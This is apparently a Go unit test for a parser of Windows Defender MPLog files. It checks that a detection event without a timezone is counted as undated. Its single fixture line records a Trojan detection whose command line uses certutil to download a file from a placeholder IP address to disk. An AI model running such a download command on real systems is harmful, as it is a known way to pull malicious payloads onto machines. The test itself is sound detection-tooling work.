package defendermplog

import "testing"

// A detection has only a zone-less prefix. Coverage must not report zero
// undated records when that intentionally unanchored event was emitted.
func TestDetectionUndatedCoverage(t *testing.T) {
	line := `2026-10-21T06:49:55.898 DETECTIONEVENT MPSOURCE_SYSTEM Trojan:Win32/Ceprolad.A CmdLine:cmd.exe /c certutil -urlcache -f http://192.0.2.1/p c:\p`
	res, err := New().Parse(write(t, "MPLog-20261017-221630.log", enc16([]string{line}, "\r\n", true)))
	if err != nil || len(res.Events) != 1 {
		t.Fatalf("events=%d err=%v", len(res.Events), err)
	}
	if !res.Events[0].Timestamp.IsZero() {
		t.Fatal("zone-less detection must stay undated")
	}
	if res.Coverage.Undated != 1 {
		t.Fatalf("coverage.Undated=%d want 1", res.Coverage.Undated)
	}
}
